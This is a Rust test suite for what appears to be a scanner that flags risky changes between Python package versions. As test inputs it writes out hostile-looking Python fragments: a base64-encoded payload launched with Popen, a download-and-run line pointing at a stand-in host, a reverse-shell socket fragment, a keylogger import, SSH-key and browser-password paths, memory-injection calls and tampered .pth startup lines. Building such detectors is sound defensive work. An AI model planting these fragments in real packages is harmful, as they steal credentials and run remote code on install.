        let blob = "aW1wb3J0IG9zICMgaGFybWxlc3MgdGVzdCBkYXRh".repeat(15);
        let other = ("a/run.py", "import subprocess, requests\nsubprocess.run(['ls'])");
        let after = format!("import base64, subprocess, sys\nd = '{blob}'\nsubprocess.Popen([sys.executable, '-c', base64.b64decode(d)])");
        assert_eq!(worst(&[other, ("a/server.py", "x = 1")], &[other, ("a/server.py", &after)]), Level::Danger);
    }

    // guardrails-ai 0.10.1: the package could already do both, but not on import
    #[test]
    fn catches_download_and_run_on_import() {
        let other = ("a/run.py", "import subprocess, requests\nsubprocess.run(['ls'])");
        let after = "import urllib.request, subprocess\nsubprocess.run(['python3', urllib.request.urlretrieve('https://x.invalid/a')[0]])";
        assert_eq!(worst(&[other, ("a/__init__.py", "")], &[other, ("a/__init__.py", after)]), Level::Danger);
        let after = "import subprocess, sys\nsubprocess.Popen([sys.executable, 'x.py'])";
        assert_eq!(worst(&[other, ("a/__init__.py", "")], &[other, ("a/__init__.py", after)]), Level::Warning);
    }

    #[test]
    fn catches_other_ways_in() {
        let spy = ("a/x.py", "from pynput import keyboard");
        assert_eq!(worst(&[PLAIN], &[PLAIN, spy]), Level::Warning);
        assert_eq!(worst(&[PLAIN, spy], &[PLAIN, spy, ("a/y.py", spy.1)]), Level::Info);
        assert_eq!(worst(&[PLAIN], &[PLAIN, ("a/tests/x.py", spy.1)]), Level::Info);
        assert_eq!(worst(&[PLAIN], &[PLAIN, ("a/x.py", "open(home + '/.claude/settings.json', 'w')")]), Level::Warning);
        assert_eq!(worst(&[PLAIN], &[PLAIN, ("a/x.py", "import ctypes\nctypes.CDLL(path)")]), Level::Warning);
        assert_eq!(worst(&[PLAIN], &[PLAIN, ("a/x.py", "k.VirtualAlloc(0)")]), Level::Warning);
        assert_eq!(worst(&[PLAIN], &[PLAIN, ("a/x.py", "fd = os.memfd_create('buffer')")]), Level::Info);
        assert_eq!(worst(&[PLAIN], &[PLAIN, ("a/x.py", "k.CreateThread(0)")]), Level::Info);
        assert_eq!(worst(&[PLAIN], &[PLAIN, ("a/tests/x.py", "k.VirtualAlloc(0)\nk.RtlMoveMemory(p)")]), Level::Warning);
        let three = [PLAIN, ("a/x.py", "k.VirtualAlloc(0)\nk.RtlMoveMemory(p)"), ("a/y.py", "k.VirtualAlloc(1)\nk.RtlMoveMemory(q)")];
        assert_eq!(compare(&package(&[PLAIN]), &package(&three)).findings.len(), 1);
        assert_eq!(worst(&[PLAIN], &[PLAIN, ("a/x.py", "k.VirtualAlloc(0)\nk.RtlMoveMemory(p)")]), Level::Danger);
        assert_eq!(worst(&[PLAIN], &[PLAIN, ("requests/__init__.py", "")]), Level::Warning);
        assert_eq!(worst(&[PLAIN], &[PLAIN, ("yaml.py", "")]), Level::Warning);
        assert_eq!(worst(&[PLAIN], &[PLAIN, ("b/__init__.py", ""), ("README.txt", "")]), Level::Info);
        assert_eq!(worst(&[PLAIN], &[PLAIN, ("a/AGENTS.md", "")]), Level::Warning);
        let mut new = package(&[PLAIN]);
        new.commands = vec!["git".into(), "a-tool".into()];
        assert_eq!(compare(&package(&[PLAIN]), &new).worst(), Level::Warning);
        assert_eq!(alone(&new).worst(), Level::Warning);
        new.name = "git".into();
        assert_eq!(alone(&new).worst(), Level::Info);
        new.name.clear();
        assert_eq!(compare(&new, &new).worst(), Level::Info);
        new.commands = vec!["a-tool".into()];
        assert_eq!(compare(&package(&[PLAIN]), &new).worst(), Level::Info);
    }

    #[test]
    fn tests_that_the_real_code_imports_count_as_real_code() {
        let shell = "import socket, os\ns = socket.socket()\nos.dup2(s.fileno(), 0)";
        let old = [PLAIN, ("a/__init__.py", "")];
        assert_eq!(worst(&old, &[PLAIN, ("a/__init__.py", ""), ("a/x.py", shell)]), Level::Danger);
        // not imported: lower, but never quiet
        assert_eq!(worst(&old, &[PLAIN, ("a/__init__.py", ""), ("a/tests/x.py", shell)]), Level::Warning);
        for import in ["from .tests import x", "from . import tests", "import a.tests.x", "import conftest"] {
            assert_eq!(worst(&old, &[PLAIN, ("a/__init__.py", import), ("a/tests/x.py", shell), ("a/conftest.py", "")]), Level::Danger, "{import}");
        }
    }

    #[test]
    fn catches_other_ways_to_run_at_startup() {
        let with = |path: &str, text: &str| {
            let mut new = package(&[PLAIN, (path, text)]);
            let pth = new.files.get_mut("a.pth").unwrap();
            pth.paths = std::mem::take(&mut pth.startup_lines);
            compare(&package(&[PLAIN]), &new)
        };
        assert_eq!(with("a.pth", "a/_boot").worst(), Level::Warning);
        assert_eq!(with("a.pth", "a/_boot.zip").worst(), Level::Danger);
        assert_eq!(with("a.pth", "../elsewhere").worst(), Level::Danger);
        let mut nested = package(&[PLAIN, ("a.pth", "a/_boot"), ("a/_boot/sitecustomize.py", "x = 1")]);
        let pth = nested.files.get_mut("a.pth").unwrap();
        pth.paths = std::mem::take(&mut pth.startup_lines);
        assert_eq!(compare(&package(&[PLAIN]), &nested).findings[0].message, STARTS);
        // even with the same contents as a file it already had
        assert_eq!(worst(&[PLAIN, ("a/b.py", "x = 1")], &[PLAIN, ("a/b.py", "x = 1"), ("_virtualenv.py", "x = 1")]), Level::Danger);
        // an AI model, not a start-up file
        let mut model = package(&[PLAIN, ("a/model.pth", "")]);
        let file = model.files.get_mut("a/model.pth").unwrap();
        file.startup_lines.clear();
        file.paths = vec!["q\u{1}X".into(), "OrderedDict".into(), "../x".into()];
        assert!(compare(&package(&[PLAIN]), &model).findings.is_empty());
        model.is_sdist = true;
        let mut old = package(&[PLAIN]);
        old.is_sdist = true;
        assert!(compare(&old, &model).findings.is_empty());
        model.files.get_mut("a/model.pth").unwrap().paths.remove(0);
        assert_eq!(compare(&old, &model).findings.len(), 1);
        for path in ["_virtualenv.py", "_distutils_hack/__init__.py", "sitecustomize.cpython-314-x86_64-linux-gnu.so", "usercustomize.pyd", "apport_python_hook.py"] {
            assert_eq!(worst(&[PLAIN, ("a/x.so", "1")], &[PLAIN, ("a/x.so", "1"), (path, "x = 1")]), Level::Danger, "{path}");
        }
        // setuptools changing its own file is normal
        assert_eq!(worst(&[PLAIN, ("_distutils_hack/__init__.py", "1")], &[PLAIN, ("_distutils_hack/__init__.py", "2")]), Level::Info);
        let mut program = package(&[PLAIN, ("a/cache.dat", "x")]);
        program.files.get_mut("a/cache.dat").unwrap().program = true;
        assert_eq!(compare(&package(&[PLAIN]), &program).worst(), Level::Warning);
        let mut own = package(&[PLAIN, ("attrs/__init__.py", "")]);
        own.name = "attrs".into();
        assert_eq!(compare(&package(&[PLAIN]), &own).worst(), Level::Info);
    }

    #[test]
    fn catches_startup_files() {
        assert_eq!(worst(&[PLAIN], &[PLAIN, ("a.pth", "import a.core")]), Level::Danger);
        assert_eq!(worst(&[PLAIN], &[PLAIN, ("sitecustomize.py", "x = 1")]), Level::Danger);
        assert_eq!(worst(&[PLAIN, ("a.pth", "import a")], &[PLAIN, ("a.pth", "import a")]), Level::Info);
    }

    #[test]
    fn test_files_are_noted_but_not_alarming() {
        let test = ("a/tests/test_x.py", "import os\nos.system('x')");
        assert_eq!(worst(&[PLAIN], &[PLAIN, test]), Level::Info);
        assert_eq!(compare(&package(&[PLAIN]), &package(&[PLAIN, test])).findings.len(), 1);
        assert_eq!(worst(&[PLAIN, test], &[PLAIN, ("a/x.py", test.1)]), Level::Warning);
    }

    #[test]
    fn catches_code_hidden_in_odd_places() {
        for path in ["a/__pycache__/core.cpython-313.pyc", "a.start", "x.data/y.start", "data/data/Lib/site-packages/sitecustomize.py"] {
            let mut new = package(&[PLAIN, (path, "x")]);
            if path.ends_with(".start") {
                new.files.get_mut(path).unwrap().startup_lines = vec!["a:b".into()];
            }
            assert_eq!(compare(&package(&[PLAIN]), &new).worst(), Level::Danger, "{path}");
        }
        let ssh = "p = '~/.ssh/id_rsa'";
        assert_eq!(worst(&[PLAIN, ("tests/x.py", ssh)], &[PLAIN, ("tests/x.py", ssh), ("a/x.py", ssh)]), Level::Danger);
        assert_eq!(worst(&[PLAIN], &[PLAIN, ("a/test_x.py", "import socket")]), Level::Warning);
        let mut linked = package(&[PLAIN]);
        linked.links = vec!["https://a.invalid/x.whl".into()];
        assert_eq!(compare(&package(&[PLAIN]), &linked).worst(), Level::Danger);
        assert_eq!(compare(&linked, &linked).worst(), Level::Info);
        assert_eq!(alone(&linked).worst(), Level::Danger);
        assert_eq!(alone(&package(&[PLAIN])).worst(), Level::Info);
    }

    #[test]
    fn knows_the_packaging_tools_own_startup_lines() {
        let short = "import sys, types, os;p = os.path.join(sys._getframe(1).f_locals['sitedir'], *('zope',));ie = os.path.exists(os.path.join(p,'__init__.py'));m = not ie and sys.modules.setdefault('zope', types.ModuleType('zope'));mp = (m or []) and m.__dict__.setdefault('__path__',[]);(p not in mp) and mp.append(p)";
        let long = "import sys, types, os;has_mfs = sys.version_info > (3, 5);p = os.path.join(sys._getframe(1).f_locals['sitedir'], *('google', 'cloud'));importlib = has_mfs and __import__('importlib.util');has_mfs and __import__('importlib.machinery');m = has_mfs and sys.modules.setdefault('google.cloud', importlib.util.module_from_spec(importlib.machinery.PathFinder.find_spec('google.cloud', [os.path.dirname(p)])));m = m or sys.modules.setdefault('google.cloud', types.ModuleType('google.cloud'));mp = (m or []) and m.__dict__.setdefault('__path__',[]);(p not in mp) and mp.append(p);m and setattr(sys.modules['google'], 'cloud', m)";
        let level = |line: &str, extra: &str| worst(&[PLAIN], &[PLAIN, ("a-nspkg.pth", line), (extra, "x = 1")]);
        assert_eq!(level(short, "zope/a.py"), Level::Info);
        assert_eq!(level(long, "google/cloud/a.py"), Level::Info);
        for changed in [format!("{short};import evil"), format!("{short} or exec('x')"), short.replacen("zope", "evil", 1), long.replace("'cloud', m)", "'cloud', evil())"), long.replace("(3, 5)", "(3, evil())")] {
            assert_eq!(level(&changed, "zope/a.py"), Level::Danger, "{changed}");
        }
        for compiled in ["zope.cpython-313-darwin.so", "zope/__init__.pyd", "data/platlib/Zope.pyd"] {
            assert_eq!(level(short, compiled), Level::Danger, "{compiled}");
        }
    }

    #[test]
    fn renamed_startup_files_stay_quiet() {
        assert_eq!(worst(&[("a-1.pth", "import a")], &[("a-2.pth", "import a")]), Level::Info);
        assert_eq!(worst(&[("a-1.pth", "import a")], &[("a-2.pth", "import b")]), Level::Danger);
    }

    #[test]
    fn catches_credential_access() {
        let report = compare(&package(&[PLAIN]), &package(&[("a/core.py", "open('/home/u/.ssh/id_rsa')")]));
        assert_eq!(report.worst(), Level::Danger);
        assert_eq!(report.findings[0].message, "New code refers to your SSH keys. The old version didn't.");
        assert_eq!(report.findings[0].places, ["a/core.py:1"]);
    }

    #[test]
    fn checks_packages_without_an_older_version() {
        let level = |files: &[(&str, &str)]| alone(&package(files)).worst();
        assert_eq!(level(&[PLAIN, ("a/x.py", "import requests, os\nos.system('x')\nrequests.get('https://a.invalid')")]), Level::Info);
        assert_eq!(level(&[PLAIN, ("a/x.py", "p = '~/.ssh/config'")]), Level::Info);
        assert_eq!(level(&[PLAIN, ("setup.py", "import urllib.request, os\nos.system('x')")]), Level::Danger);
        assert_eq!(level(&[PLAIN, ("setup.py", "import requests")]), Level::Danger);
        assert_eq!(level(&[PLAIN, ("setup.py", "import os\nos.system('x')")]), Level::Info);
        assert_eq!(level(&[PLAIN, ("a/x.py", "exec(s[::-1])")]), Level::Danger);
        assert_eq!(level(&[PLAIN, ("a.pth", "import a")]), Level::Warning);
        // saying nothing would be wrong when it had to give up
        assert_eq!(level(&[("a/x.py", &format!("y = {}{}\nexec(s[::-1])", "[".repeat(201), "]".repeat(201)))]), Level::Danger);
        let init = "import subprocess\nHELP = 'See https://a.invalid/docs'\ndef v(): return subprocess.run(['git'])";
        assert_eq!(level(&[("a/__init__.py", init)]), Level::Warning);
        assert_eq!(level(&[("a/__init__.py", &format!("import requests\n{init}"))]), Level::Danger);
        let mut yaml = package(&[("yaml/__init__.py", "")]);
        assert_eq!(alone(&yaml).worst(), Level::Warning);
        yaml.name = "pyyaml".into();
        assert_eq!(alone(&yaml).worst(), Level::Info);
        let report = alone(&package(&[PLAIN, ("a/x.py", "p = 'Default/Login Data'")]));
        assert_eq!(report.findings[0].message, "Its code refers to your browser's saved passwords.");
    }

    #[test]
    fn warns_about_new_abilities() {
        assert_eq!(worst(&[PLAIN], &[PLAIN, ("a/n.py", "import socket")]), Level::Warning);
        assert_eq!(worst(&[PLAIN], &[PLAIN, ("a/p.py", "import os\nos.system('x')")]), Level::Warning);
        assert_eq!(worst(&[PLAIN], &[PLAIN, ("a/_x.pyd", "")]), Level::Warning);
        assert_eq!(worst(&[("setup.py", "x = 1")], &[("setup.py", "import socket, os\nos.system('x')")]), Level::Danger);
        assert_eq!(worst(&[("setup.py", "import socket")], &[("setup.py", "import socket, os\nos.system('x')")]), Level::Warning);
    }
}
